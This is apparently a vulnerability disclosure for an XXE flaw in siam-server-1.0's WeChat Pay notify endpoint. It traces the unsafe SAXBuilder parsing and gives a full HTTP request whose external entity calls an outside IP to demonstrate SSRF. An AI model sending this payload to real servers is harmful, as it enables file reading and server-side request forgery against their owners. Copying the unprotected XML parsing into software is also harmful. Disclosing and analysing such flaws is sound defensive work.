## Vulnerability Introduction

The `/siam-server/rest/member/wxPay/notify` interface of siam-server-1.0 version has an XXE injection vulnerability. Attackers can achieve file reading and SSRF risks by parsing XML statements that introduce external entities.

## vulnerability analysis

Vulnerability class file：** `BOOT-INF/classes/com/siam/package_weixin_pay/util/PayUtil.class`
![Pasted image 20260524145753.png](https://github.com/chunliunai/picx-images-hosting/raw/master/屏幕截图-2026-05-24-113105.64ehlwhy5w.webp)
The `doXMLParse` method receives the `String strxml` parameter, performs only a `String2InputStream` conversion, and then passes it to `SAXBuilder.build()` for parsing. It does not call `setFeature` to disable external entities, does not set `setExpandEntities(false)`, and does not enable any XML security configurations. This results in XXE injection, allowing attackers to read server files or initiate SSRF to fetch external data.

**Vulnerability triggering file：** `siam-system/system-provider/src/main/java/com/siam/system/modular/package_order/controller/member/internal/WxPayController.java`
![Pasted image 20260524145801.png](https://github.com/chunliunai/picx-images-hosting/raw/master/屏幕截图-2026-05-24-113410.8z75rox3nx.webp)
The `wxNotify` method receives an `HttpServletRequest` request, directly reads the original XML message through `request.getInputStream()`, and passes it into the `PayUtil.doXMLParse()` method, without performing external entity filtering and verification on the XML message.

## Vulnerability reproduction

### data packet

```http
GET /siam-server/rest/member/wxPay/notify HTTP/1.1
Host: 192.168.214.1:9200
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:151.0) Gecko/20100101 Firefox/151.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9,zh-TW;q=0.8,zh-HK;q=0.7,en-US;q=0.6,en;q=0.5
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Upgrade-Insecure-Requests: 1
Priority: u=0, i
Content-Length: 143

<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://47.99.65.58/test">]>
<xml><return_code>&xxe;</return_code><out_trade_no>test</out_trade_no></xml>
```
![Pasted image 20260524145812.png](https://github.com/chunliunai/picx-images-hosting/raw/master/屏幕截图-2026-05-24-113557.41yoxujaep.webp)
The request has been received
![Pasted image 20260524145820.png](https://github.com/chunliunai/picx-images-hosting/raw/master/屏幕截图-2026-05-24-113626.3627ie5nt0.webp)